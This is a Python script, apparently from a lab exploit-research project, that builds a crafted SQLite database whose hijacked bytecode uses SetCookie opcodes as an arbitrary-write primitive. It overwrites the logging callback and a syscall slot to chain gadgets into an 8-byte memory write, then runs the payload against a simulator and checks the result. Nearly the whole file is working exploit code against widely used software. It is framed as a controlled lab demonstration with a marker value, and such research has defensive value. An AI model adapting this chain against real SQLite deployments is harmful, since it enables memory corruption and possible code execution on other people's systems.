#!/usr/bin/env python3
"""exp_stage2.py - lab end-to-end demo of the STEP-2 chain (agents/jop-step2 §3,
agents/blueprint-root §3.3 "xlog_unixclose").

One VACUUM main INTO (READONLY, dynamic SQL montage of agents/xlog-lab; the
hijacked Vdbe of ty_idx resumes at pc=4 => 8 x Goto(8) trampoline):

  slot  8     SetCookie P1=2 P2=301 P3=bswap32(T-36)   pivot aData low32 -> T-36
  slots 9..  SetCookie ...                             10 dwords (lab, high32 0):
     [T+0x00] = &nb_xlog_gadget   xLog        (S(gadget) in the Apple plan)
     [T+0x08] = T                  pLogArg
     [T+0x18] = &nb_unixclose      fn          (S(T), unixClose, via gadget [p+0x18])
     [T+0x20] = A0                 arg         (via gadget [p+0x20])
     [A0+0x18] = 0xffffffff        unixFile: bit31 => skip close(fd)
     [A0+0x68] = &nb_src           arg0
     [A0+0x58] = &nb_write_target  arg1
     nb_asys_munmap_slot = &nb_write8_thunk   (aSyscall.munmap slot <- F)
     [nb_src+8] = marker low/high  (8-byte value read by F at [arg0+8])
  last        Halt P1=11  -> sqlite3VdbeLogAbort -> _sqlite3_log -> xLog
                          -> gadget -> T(A0) -> F(arg0, arg1) -> 8-byte write
"""
import argparse, os, subprocess, sys
import common, gen_ff
import mkprog
from mkprog import op, check_framing

MARKER_DEFAULT = 0x1122334455667788


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, 'big'), 'little')


def build_writes(pa, marker, noslot=False):
    """List of (address, value32) written by OP_SetCookie after the pivot."""
    T, a0, src, tgt = pa['xlog'], pa['a0'], pa['src'], pa['target']
    w = [
        (a0 + 0x18, 0xffffffff),                 # skip close(fd)
        (src + 8, marker & 0xffffffff),          # [arg0+8] low
        (src + 12, (marker >> 32) & 0xffffffff), # [arg0+8] high
        (a0 + 0x68, src & 0xffffffff),           # arg0 = &nb_src
        (a0 + 0x58, tgt & 0xffffffff),           # arg1 = &nb_write_target
        (T + 0x18, pa['unixclose'] & 0xffffffff),  # fn = T (xTestCallback in the lab)
        (T + 0x20, a0 & 0xffffffff),             # arg = A0 (bLocaltimeFault in the lab)
        (T + 0x08, T & 0xffffffff),              # pLogArg = T
    ]
    if not noslot:
        w.append((pa['munmapslot'], pa['write8'] & 0xffffffff))  # slot <- F
    # xLog is written LAST (no sqlite3_log between the writes and the swap)
    w.append((T + 0x00, pa['gadget'] & 0xffffffff))
    return w


def make_payload(pa, marker, noslot=False):
    T = pa['xlog']
    for k in ('xlog', 'plogarg', 'xtest', 'blocal', 'gadget', 'unixclose',
              'write8', 'munmapslot', 'a0', 'src', 'target'):
        assert (pa[k] >> 32) == 0, 'lab binary must be non-PIE (high32 0): %s' % k
    assert pa['plogarg'] == T + 8, (hex(pa['plogarg']), hex(T))
    assert pa['xtest'] == T + 0x18, (hex(pa['xtest']), hex(T))
    assert pa['blocal'] == T + 0x20, (hex(pa['blocal']), hex(T))
    writes = build_writes(pa, marker, noslot=noslot)
    ops = [op('Goto', p2=8) for _ in range(8)]
    ops.append(op('SetCookie', p1=2, p2=301, p3=bswap32((T - 36) & 0xffffffff)))
    for (D, val) in writes:
        assert (D - T) % 4 == 0, (hex(D), hex(T))
        p2 = (D - T) // 4
        assert -0x80000000 <= p2 <= 0x7fffffff, (hex(D), p2)
        ops.append(op('SetCookie', p1=2, p2=p2, p3=bswap32(val)))
    ops.append(op('Halt', p1=11))
    return mkprog.make_payload(ops), writes


def run(tag='s2', marker=MARKER_DEFAULT, noslot=False, control=False, trace=1, quiet=False):
    pa = common.probe()
    if control:
        ops = [op('Goto', p2=8) for _ in range(8)] + [op('Halt', p1=11)]
        pay = mkprog.make_payload(ops)
        writes = []
    else:
        pay, writes = make_payload(pa, marker, noslot=noslot)
    ok, est, out = check_framing(pay)
    if not quiet:
        print('T(&sqlite3Config.xLog)=%#x  gadget=%#x  unixclose(T)=%#x  write8(F)=%#x'
              % (pa['xlog'], pa['gadget'], pa['unixclose'], pa['write8']))
        print('A0=%#x src=%#x target=%#x munmapslot=%#x marker=%#x'
              % (pa['a0'], pa['src'], pa['target'], pa['munmapslot'], marker))
        print('opcodes: pivot + %d SetCookie + Halt = %d (trampoline 8 Goto)'
              % (len(writes), 1 + len(writes) + 1))
        print('framing=%s est=%d outlen=%d' % (ok, est, len(out)))
    if not ok:
        print('WARNING: framing of the payload as built is NOT transparent')

    src = os.path.join(common.WORK, 'src_%s.db' % tag)
    db = os.path.join(common.WORK, '%s.db' % tag)
    outdb = os.path.join(common.WORK, 'o%s.db' % tag)
    common.gen_pw.build(src, pay, 42, 1016, None)
    gen_ff.build(src, db, [])
    env = dict(os.environ, NB_XLOG_TRACE=str(trace), NB_SETCOOKIE='1', NB_FTSTAB='1',
               NB_JOP_TRACE='1', NB_JOP_MAX='4')
    p = subprocess.run([common.SIM, 'run', db, outdb], capture_output=True, text=True,
                       env=env, timeout=180)
    open(os.path.join(common.HERE, 'logs', '%s.err' % tag), 'w').write(p.stderr)
    open(os.path.join(common.HERE, 'logs', '%s.out' % tag), 'w').write(p.stdout)
    if not quiet:
        print('=== %s exit=%d' % (tag, p.returncode))
        keys = ('NBXLOG_LOG', 'NBXLOG_GADGET', 'NBX2_', 'NBSEGV ', 'NBXLOG_SUMMARY',
                'VACUUM main INTO')
        for l in (p.stdout + p.stderr).splitlines():
            if any(k in l for k in keys):
                print(' ', l[:220])
    return p, ok, pa, writes


def check_run(p, pa, marker, noslot, control, quiet=True):
    """Return (ok, summary_line)."""
    e = p.stderr
    lines = [l for l in e.splitlines() if l.startswith('NBX2_SUMMARY(segv)')]
    summ = lines[-1] if lines else '(no NBX2_SUMMARY(segv))'
    if control:
        ok = ('NBX2_SUMMARY(segv) gadget=0 unixclose=0 write8=0' in summ
              and 'NBXLOG_LOG rc=11 xLog=(nil)' in e)
    elif noslot:
        ok = (('NBX2_MUNMAP_ORIG called' in e) and ('unixclose=1 write8=0 munmap_orig=1' in summ)
              and ('target=0x%016x' % 0xCAFEBABE12345678) in summ)
    else:
        ok = (('NBX2_WRITE8' in e) and ('unixclose=1 write8=1' in summ)
              and ('target=0x%016x' % marker) in summ and ('a0_zero=1' in summ))
    return ok, summ


def summary(tag='s2', marker=MARKER_DEFAULT, noslot=False, control=False):
    p, ok, pa, writes = run(tag, marker=marker, noslot=noslot, control=control, quiet=True)
    good, summ = check_run(p, pa, marker, noslot, control)
    print('%-6s exit=%-3d framing=%s %s %s'
          % (tag, p.returncode, ok, 'OK ' if good else 'FAIL', summ))
    return good


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('tag', nargs='?', default='s2')
    ap.add_argument('--marker', type=lambda x: int(x, 0), default=MARKER_DEFAULT)
    ap.add_argument('--repeat', type=int, default=0)
    ap.add_argument('--noslot', action='store_true')
    ap.add_argument('--control', action='store_true')
    a = ap.parse_args()
    if a.repeat:
        good = 0
        for i in range(a.repeat):
            if summary('%s_r%02d' % (a.tag, i), a.marker):
                good += 1
        print('REPEAT %d/%d OK' % (good, a.repeat))
        return 0 if good == a.repeat else 1
    if a.control or a.noslot:
        return 0 if summary(a.tag, a.marker, noslot=a.noslot, control=a.control) else 1
    p, ok, pa, writes = run(a.tag, marker=a.marker)
    good, summ = check_run(p, pa, a.marker, False, False)
    print('VERDICT %s: %s' % (a.tag, 'OK' if good else 'FAIL'))
    return 0 if good else 1


if __name__ == '__main__':
    sys.exit(main())
